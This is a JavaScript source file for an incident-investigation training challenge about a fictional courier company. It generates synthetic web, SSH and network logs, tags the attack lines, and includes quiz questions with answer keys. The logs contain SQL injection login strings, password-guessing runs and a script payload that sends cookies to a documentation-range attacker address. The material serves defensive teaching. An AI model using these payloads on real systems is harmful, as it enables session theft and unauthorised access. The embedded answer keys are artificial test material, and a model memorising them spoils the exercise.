// CyberCompanion Incident Investigation challenge: the case file (fictional evidence logs and grading data).
// DOM-free. Browser: window.IncidentCase. Node: module.exports (tests).
// Everything here is invented: Pinecrest Couriers does not exist and 203.0.113.0/24 is a documentation range.
(function () {
  'use strict';

  const COMPANY = 'Pinecrest Couriers';
  const HOST = 'portal.pinecrest-couriers.local';
  const ATTACKER_IP = '203.0.113.45';
  const WEB = '10.20.1.10';
  const ARROW = '→';

  // Tiny deterministic generator so the "normal" traffic is identical on every load.
  let seed = 20261031;
  function rnd(n) {
    seed = (Math.imul(seed, 1664525) + 1013904223) >>> 0;
    return Math.floor((seed / 4294967296) * n);
  }
  function pick(a) { return a[rnd(a.length)]; }
  function p2(n) { return (n < 10 ? '0' : '') + n; }
  // t is milliseconds since 08:00:00 on 31 Oct 2026.
  function hms(t) {
    const s = Math.floor(t / 1000) + 8 * 3600;
    return p2(Math.floor(s / 3600)) + ':' + p2(Math.floor(s / 60) % 60) + ':' + p2(s % 60);
  }
  function at(h, m, s, ms) { return ((h - 8) * 3600 + m * 60 + s) * 1000 + (ms || 0); }

  // ---------- access log (Apache combined) ----------
  const UA_WIN = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36';
  const UA_MAC = 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Safari/605.1.15';
  const UA_FF = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/118.0';
  const UA_NMAP = 'Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)';
  const REF = 'https://' + HOST;

  function acc(t, ip, user, method, path, status, size, ref, ua) {
    return {
      t: t,
      text: ip + ' - ' + user + ' [31/Oct/2026:' + hms(t) + ' +0000] "' + method + ' ' + path + ' HTTP/1.1" ' +
        status + ' ' + size + ' "' + ref + '" "' + ua + '"'
    };
  }

  const accessRaw = [];
  const staff = [
    ['10.20.4.37', 'mpatel', UA_WIN], ['10.20.4.52', 'jokafor', UA_MAC], ['10.20.3.14', 'lchen', UA_FF],
    ['10.20.3.88', 'dwalsh', UA_WIN], ['10.20.5.9', 'sromero', UA_MAC], ['10.20.2.61', 'tbrandt', UA_WIN]
  ];
  const pages = [
    ['GET', '/', 200, 5120], ['GET', '/dashboard.php', 200, 9344], ['GET', '/track.php?parcel=PC-4471', 200, 3188],
    ['GET', '/track.php?parcel=PC-5120', 200, 3190], ['GET', '/track.php?parcel=PC-2093', 200, 3175],
    ['GET', '/support/', 200, 4410], ['GET', '/reports/daily.php', 200, 15872], ['GET', '/depots.php', 200, 6702],
    ['GET', '/css/site.css', 200, 21733], ['GET', '/css/site.css', 304, 0], ['GET', '/js/app.js', 200, 48210],
    ['GET', '/js/app.js', 304, 0], ['GET', '/images/logo.png', 200, 8841], ['GET', '/images/van.jpg', 200, 122904],
    ['GET', '/images/depot-map.png', 200, 64310], ['GET', '/favicon.ico', 404, 196], ['GET', '/favicon.ico', 200, 1150],
    ['GET', '/staff/handbook.pdf', 200, 482113], ['POST', '/login.php', 302, 0], ['POST', '/login.php', 302, 0],
    ['POST', '/track.php', 200, 3201], ['GET', '/logout.php', 302, 0]
  ];
  // health check every ten minutes
  for (let m = 0; m <= 210; m += 10) {
    accessRaw.push(acc(at(8, m, 0) + 5000, '10.20.0.5', '-', 'GET', '/healthz', 200, 2, '-', 'HealthCheck/1.0'));
  }
  // staff browsing
  for (let i = 0; i < 77; i++) {
    const s = pick(staff);
    const pg = pick(pages);
    const t = at(8, 0, 20) + rnd(3 * 3600 + 29 * 60) * 1000;
    const isAsset = /\.(css|js|png|jpg|ico|pdf)$/.test(pg[1]);
    accessRaw.push(acc(t, s[0], isAsset || pg[1] === '/login.php' ? '-' : s[1], pg[0], pg[1], pg[2], pg[3],
      pg[0] === 'POST' ? REF + '/login.php' : isAsset ? REF + '/dashboard.php' : REF + '/', s[2]));
  }
  // staff open support tickets (ordinary)
  accessRaw.push(acc(at(9, 52, 31), '10.20.4.37', 'mpatel', 'GET', '/support/ticket.php?id=88', 200, 3920, REF + '/support/', UA_WIN));
  accessRaw.push(acc(at(9, 12, 3), '10.20.3.14', 'lchen', 'GET', '/support/ticket.php?id=87', 200, 3611, REF + '/support/', UA_FF));

  // attack traces (tagged with the stage they belong to)
  const reconPaths = [
    ['/admin', 404, 196], ['/administrator/', 404, 196], ['/phpmyadmin/', 404, 196], ['/wp-login.php', 404, 196],
    ['/.git/HEAD', 404, 196], ['/.env', 404, 196], ['/server-status', 403, 199], ['/cgi-bin/', 403, 199],
    ['/test', 404, 196], ['/old', 404, 196], ['/config.php', 404, 196], ['/robots.txt', 404, 196],
    ['/backup', 301, 235], ['/login', 404, 196]
  ];
  reconPaths.forEach((p, i) => {
    const l = acc(at(9, 2, 11) + i * 380, ATTACKER_IP, '-', 'GET', p[0], p[1], p[2], '-', UA_NMAP);
    l.stage = 'recon';
    accessRaw.push(l);
  });
  [
    [at(9, 15, 42), '/login.php?user=admin%27&pass=x', 500, 612],
    [at(9, 15, 58), '/login.php?user=admin%27+OR+%271%27%3D%271%27--+&pass=x', 302, 0],
    [at(9, 16, 20), '/login.php?user=%27+OR+1%3D1--+&pass=x', 302, 0]
  ].forEach((p) => {
    const l = acc(p[0], ATTACKER_IP, '-', 'GET', p[1], p[2], p[3], '-', UA_WIN);
    l.stage = 'sqli';
    accessRaw.push(l);
  });
  [
    [at(9, 41, 8), '/support/submit.php?subject=Parcel+late&message=%3Cscript%3Ealert(1)%3C%2Fscript%3E'],
    [at(9, 41, 47), '/support/submit.php?subject=Parcel+late&message=%3Cscript%3Efetch(%27http%3A%2F%2F' + ATTACKER_IP + '%3A8080%2Fc%3F%27%2Bdocument.cookie)%3C%2Fscript%3E']
  ].forEach((p) => {
    const l = acc(p[0], ATTACKER_IP, 'admin', 'GET', p[1], 302, 0, REF + '/support/', UA_WIN);
    l.stage = 'xss';
    accessRaw.push(l);
  });
  [
    [at(10, 5, 3), '/backup/', 200, 1893],
    [at(10, 5, 29), '/backup/portal-db-2026-10.sql.gz', 200, 48211904]
  ].forEach((p) => {
    const l = acc(p[0], ATTACKER_IP, '-', 'GET', p[1], p[2], p[3], '-', UA_WIN);
    l.stage = 'misconfig';
    accessRaw.push(l);
  });

  // ---------- auth log (sshd syslog) ----------
  const authRaw = [];
  let pid = 1100;
  function au(t, proc, text, procPid) {
    authRaw.push({ t: t, text: 'Oct 31 ' + hms(t) + ' web01 ' + proc + '[' + procPid + ']: ' + text });
  }
  au(at(8, 0, 3), 'sshd', 'Server listening on 0.0.0.0 port 22.', 812);
  const sessions = [
    ['ops', '10.20.2.15', 8, 6, 14], ['ops', '10.20.2.15', 8, 41, 6], ['deploy', '10.20.2.20', 8, 55, 3],
    ['ops', '10.20.2.15', 9, 24, 22], ['deploy', '10.20.2.20', 9, 48, 4], ['ops', '10.20.2.15', 10, 33, 9],
    ['ops', '10.20.2.15', 10, 47, 17], ['deploy', '10.20.2.20', 11, 6, 5]
  ];
  sessions.forEach((s) => {
    pid += 37 + rnd(60);
    const port = 40000 + rnd(20000);
    const t = at(s[2], s[3], 11 + rnd(40));
    au(t, 'sshd', 'Accepted publickey for ' + s[0] + ' from ' + s[1] + ' port ' + port + ' ssh2: RSA SHA256:k3Zp9Qx1' + (s[3] + 10) + 'vT7mWc2HnR4aYb8LdEe5JfUo', pid);
    au(t + 200, 'sshd', 'pam_unix(sshd:session): session opened for user ' + s[0] + '(uid=' + (s[0] === 'ops' ? 1001 : 1002) + ') by (uid=0)', pid);
    const end = t + s[4] * 60000;
    au(end, 'sshd', 'Received disconnect from ' + s[1] + ' port ' + port + ':11: disconnected by user', pid);
    au(end + 100, 'sshd', 'pam_unix(sshd:session): session closed for user ' + s[0], pid);
  });
  [8, 9, 10, 11].forEach((h) => {
    const cp = 2000 + h * 11;
    au(at(h, 17, 1), 'CRON', 'pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)', cp);
    au(at(h, 17, 2), 'CRON', 'pam_unix(cron:session): session closed for user root', cp);
  });
  // a staff typo, then success
  au(at(9, 33, 40), 'sshd', 'Failed password for ops from 10.20.4.37 port 52114 ssh2', 1511);
  au(at(9, 33, 49), 'sshd', 'Accepted password for ops from 10.20.4.37 port 52114 ssh2', 1511);

  const guesses = ['admin', 'root', 'test', 'oracle', 'ubuntu', 'user', 'support', 'ops', 'ftp', 'guest', 'pi', 'postgres', 'backup', 'jenkins', 'git', 'www-data', 'deploy'];
  const realUsers = ['root', 'ops', 'deploy'];
  guesses.forEach((u, i) => {
    const t = at(10, 21, 7) + i * 2300;
    const l = {
      t: t,
      text: 'Oct 31 ' + hms(t) + ' web01 sshd[' + (2210 + i) + ']: Failed password for ' +
        (realUsers.indexOf(u) === -1 ? 'invalid user ' : '') + u + ' from ' + ATTACKER_IP + ' port ' + (51200 + i * 7) + ' ssh2',
      stage: 'bruteforce'
    };
    authRaw.push(l);
  });
  authRaw.push({
    t: at(10, 21, 7) + 17 * 2300,
    text: 'Oct 31 ' + hms(at(10, 21, 7) + 17 * 2300) + ' web01 sshd[2227]: Accepted password for deploy from ' + ATTACKER_IP + ' port 51331 ssh2',
    stage: 'bruteforce'
  });

  // ---------- capture summary ----------
  const capRaw = [];
  function cap(t, src, dst, proto, info, stage) {
    const l = { t: t, text: hms(t) + '.' + ('00' + (t % 1000)).slice(-3) + '  ' + src + ' ' + ARROW + ' ' + dst + '  ' + proto + '  ' + info };
    if (stage) l.stage = stage;
    capRaw.push(l);
  }
  [80, 22, 443, 21, 23, 25, 3306, 8080].forEach((port, i) => {
    cap(at(9, 2, 10, 204 + i * 11), ATTACKER_IP, WEB, 'TCP', (41022 + i) + ' > ' + port + ' [SYN]', 'recon');
  });
  for (let i = 0; i < 5; i++) {
    cap(at(10, 21, 7 + i * 9, 120), ATTACKER_IP, WEB, 'TCP', (51200 + i * 7) + ' > 22 [SYN]', 'bruteforce');
  }
  const staffIps = ['10.20.4.37', '10.20.4.52', '10.20.3.14', '10.20.3.88', '10.20.5.9'];
  const normalCap = [
    (t, c) => cap(t, c, '10.20.0.2', 'DNS', 'Standard query A ' + HOST),
    (t, c) => cap(t, '10.20.0.2', c, 'DNS', 'Standard query response A ' + WEB),
    (t, c) => cap(t, c, WEB, 'TCP', (49000 + rnd(9000)) + ' > 443 [SYN]'),
    (t, c) => cap(t, c, WEB, 'TLS', 'Application Data, ' + (200 + rnd(900)) + ' bytes'),
    (t, c) => cap(t, WEB, c, 'TLS', 'Application Data, ' + (1200 + rnd(8000)) + ' bytes'),
    (t, c) => cap(t, WEB, '10.20.0.3', 'NTP', 'Client request, version 4'),
    (t, c) => cap(t, '10.20.0.5', WEB, 'TCP', '38214 > 80 [PSH, ACK] GET /healthz'),
    (t, c) => cap(t, '10.20.2.15', WEB, 'TCP', '50122 > 22 [PSH, ACK] Encrypted packet'),
    (t, c) => cap(t, '10.20.0.7', WEB, 'ICMP', 'Echo (ping) request')
  ];
  for (let i = 0; i < 27; i++) {
    normalCap[i % normalCap.length](at(8, 0, 30) + rnd(3 * 3600 + 29 * 60) * 1000 + rnd(1000), pick(staffIps));
  }

  // ---------- assemble ----------
  const SOURCE_DEFS = [
    { id: 'access', name: 'Web access log', raw: accessRaw, prefix: 'a' },
    { id: 'auth', name: 'SSH authentication log', raw: authRaw, prefix: 'u' },
    { id: 'capture', name: 'Network capture summary', raw: capRaw, prefix: 'c' }
  ];
  const stageEvidence = { recon: [], sqli: [], xss: [], misconfig: [], bruteforce: [] };
  const SOURCES = SOURCE_DEFS.map((d) => {
    const sorted = d.raw.slice().sort((a, b) => a.t - b.t);
    return {
      id: d.id,
      name: d.name,
      lines: sorted.map((l, i) => {
        const id = d.prefix + '-' + ('00' + (i + 1)).slice(-3);
        if (l.stage) stageEvidence[l.stage].push(id);
        return { id: id, text: l.text };
      })
    };
  });

  function filterLines(lines, query) {
    const q = String(query == null ? '' : query).toLowerCase();
    if (!q) return lines.slice();
    return lines.filter((l) => l.text.toLowerCase().indexOf(q) !== -1);
  }

  // ---------- stages ----------
  const STAGES = [
    {
      id: 'recon',
      module: 'Nmap',
      title: 'Stage 1: Reconnaissance',
      desc: 'Before attacking, someone checked what the server had to offer. Find the log lines that prove it.',
      look: 'One address asking for many pages that do not exist within a few seconds, often with an unusual tool name in the browser details.',
      hint: 'Filter the web access log for 404 and look for one address that appears over and over in the same few seconds.',
      evidence: stageEvidence.recon,
      marks: [ATTACKER_IP],
      found: 'You found the <b>scanning burst</b>: one address tried about a dozen common admin, config and backup paths in roughly five seconds, mostly getting <code>404</code>, and announced a scanning tool in its browser details. The capture shows the same address knocking on several service ports at once. Nobody browses like that.',
      why: 'Scanners map out what is running before the real attack. A burst of errors from one address is the earliest warning you get, and it also tells you which address to follow through the rest of the logs.'
    },
    {
      id: 'sqli',
      module: 'SQL Injection',
      title: 'Stage 2: The injected login',
      desc: 'Someone got into the staff portal without knowing a password. Find the requests that tricked the login.',
      look: 'Requests to the login page where the username holds quote marks and logic words instead of a name, followed by a successful redirect.',
      hint: 'Filter for login.php and look for odd characters (%27 is an encoded quote) in the request.',
      evidence: stageEvidence.sqli,
      marks: ['%27'],
      found: 'You found the <b>injected login</b>: a lone quote made the page crash with a <code>500</code> (a sign the input goes straight into the database query), then <code>OR 1=1</code> style input logged in with no password.',
      why: 'The login built its database query from raw text, so the attacker rewrote the question the database was asking. Parameterised queries stop this, because input is only ever treated as data.'
    },
    {
      id: 'xss',
      module: 'Cross-Site Scripting',
      title: 'Stage 3: The planted script',
      desc: 'A support ticket was used to run code in a colleague\'s browser. Find the request that planted it.',
      look: 'A support ticket submission whose message holds script tags (encoded in the address), one of which sends the browser\'s cookie somewhere else.',
      hint: 'Filter the web access log for submit.php, or for the encoded start of a script tag.',
      evidence: stageEvidence.xss,
      marks: ['%3Cscript%3E'],
      found: 'You found the <b>planted script</b>: first a harmless test, then a script that would send the viewer\'s session cookie to an outside address when a staff member opened the ticket.',
      why: 'The ticket page showed the message as raw HTML, so the script ran in the staff member\'s browser with their login. Encoding output and setting cookies HttpOnly would have stopped it.'
    },
    {
      id: 'misconfig',
      module: 'Security Misconfiguration',
      title: 'Stage 4: The exposed backup',
      desc: 'Data left the building without any hacking at all. Find the proof of what was downloaded.',
      look: 'A successful request for a database backup archive in a folder that should never be reachable from the internet, with a very large response size.',
      hint: 'Filter for /backup/, then compare the response sizes. Normal pages are a few kilobytes.',
      evidence: stageEvidence.misconfig,
      marks: ['/backup/'],
      found: 'You found the <b>exposed backup</b>: the folder listing opened with <code>200</code> and the database archive came down in full (about 48 MB, far bigger than any page).',
      why: 'Nothing was broken here. A backup was left in the web root with directory listing on, so anyone who found the folder could take it. The scan in stage 1 showed the attacker where to look.'
    },
    {
      id: 'bruteforce',
      module: 'Hydra',
      title: 'Stage 5: The password guessing',
      desc: 'The attacker also reached the server\'s remote login. Find the guessing run and the guess that worked.',
      look: 'A long run of failed password lines for many different usernames from one address, a couple of seconds apart, ending in one success from that same address.',
      hint: 'In the SSH log filter for Failed password, then look at what comes right after the last failure from that address.',
      evidence: stageEvidence.bruteforce,
      marks: [ATTACKER_IP],
      found: 'You found the <b>password guessing run</b>: seventeen failures in under a minute across common account names, then <code>Accepted password for deploy</code> from the same address. That is the moment the attacker got a shell.',
      why: 'Password logins on the server let an automated tool try names and passwords all day. Key-only logins, lockouts or rate limits, and a strong unique password on every account close this door.'
    }
  ];

  const CONTAIN = {
    id: 'contain',
    module: 'All modules',
    title: 'Stage 6: Containment',
    desc: 'You know what happened. Choose the best fix for each stage of the breach.',
    look: 'No log line this time. Pick the fix that removes the cause of each stage, not just the symptom.',
    hint: 'Ask yourself which option would have stopped that exact stage from working.',
    questions: [
      {
        id: 'q-recon',
        prompt: 'Stage 1 (scanning): what helps most?',
        options: [
          'Hide the server name from the home page and from every error page',
          'Rate limit and alert on error bursts, and remove unused services',
          'Ask the scanner politely to stop, and then wait to see whether it does'
        ],
        answer: 1,
        explain: [
          'Hiding a banner helps a little, but the scan still works and the burst would not be noticed.',
          'Right. You cannot stop people looking, but you can notice it fast, slow it down and leave less to find.',
          'Scanners ignore requests. Controls have to be technical.'
        ]
      },
      {
        id: 'q-sqli',
        prompt: 'Stage 2 (injected login): what fixes the cause?',
        options: [
          'Use parameterised queries, so input is only data',
          'Block the words OR and UNION and quote marks in the username box',
          'Make the error page say less about the database behind it'
        ],
        answer: 0,
        explain: [
          'Right. With parameterised queries a quote in the username is just a character, so the query cannot be rewritten.',
          'Word blocklists are easy to get around and break real names. The query itself is the problem.',
          'Quieter errors are good practice but the login would still be injectable.'
        ]
      },
      {
        id: 'q-xss',
        prompt: 'Stage 3 (planted script): what fixes the cause?',
        options: [
          'Tell staff not to open support tickets from people they do not know',
          'Delete the ticket and carry on with the rest of the queue',
          'Encode ticket text on output and set HttpOnly cookies'
        ],
        answer: 2,
        explain: [
          'Staff have to read tickets. The page must be safe to open.',
          'Removing one ticket leaves the hole open for the next one.',
          'Right. Encoding turns the script into harmless text, and HttpOnly keeps scripts from reading the session cookie.'
        ]
      },
      {
        id: 'q-misconfig',
        prompt: 'Stage 4 (exposed backup): what fixes the cause?',
        options: [
          'Compress the backup so it is smaller and quicker to store',
          'Keep backups outside the web root and turn off directory listing',
          'Rename the backup file to something much harder to guess'
        ],
        answer: 1,
        explain: [
          'Size makes no difference to whether someone can download it.',
          'Right. Backups should never be reachable over the web at all.',
          'A harder name is hiding, not protection. A listing would still reveal it.'
        ]
      },
      {
        id: 'q-bruteforce',
        prompt: 'Stage 5 (password guessing): what closes this door best?',
        options: [
          'Ask users to log in less often than they do today',
          'Change the SSH port to a different number and stop there',
          'Allow only key-based SSH logins and lock out repeats'
        ],
        answer: 2,
        explain: [
          'How often people log in has nothing to do with it.',
          'A new port only delays a scan. The password guessing would still work once it is found.',
          'Right. With no password logins there is nothing to guess, and lockouts stop the run anyway.'
        ]
      }
    ]
  };

  const TIMELINE = [
    { time: '09:02', stageId: 'recon', text: 'The attacker scans the web server and finds a /backup path.' },
    { time: '09:15', stageId: 'sqli', text: 'An injected login gets them into the staff portal.' },
    { time: '09:41', stageId: 'xss', text: 'A script planted in a support ticket targets staff cookies.' },
    { time: '10:05', stageId: 'misconfig', text: 'The exposed database backup is downloaded in full.' },
    { time: '10:21', stageId: 'bruteforce', text: 'Password guessing against SSH succeeds for the deploy account.' }
  ];

  const banner = {
    title: 'Incident at ' + COMPANY,
    text: COMPANY + ' has been breached. You have three sets of logs from the morning: the web access log, the SSH log and a network capture. Work out how it happened, tag the lines that prove each stage, then choose the fixes.'
  };

  const lineStage = {};
  STAGES.forEach((s) => s.evidence.forEach((id) => { lineStage[id] = s.id; }));
  function stageForLine(lineId) {
    return Object.prototype.hasOwnProperty.call(lineStage, lineId) ? lineStage[lineId] : null;
  }

  const IncidentCase = { COMPANY, HOST, ATTACKER_IP, SOURCES, filterLines, STAGES, CONTAIN, stageForLine, TIMELINE, banner };

  if (typeof window !== 'undefined') window.IncidentCase = IncidentCase;
  if (typeof module !== 'undefined' && module.exports) module.exports = IncidentCase;
})();
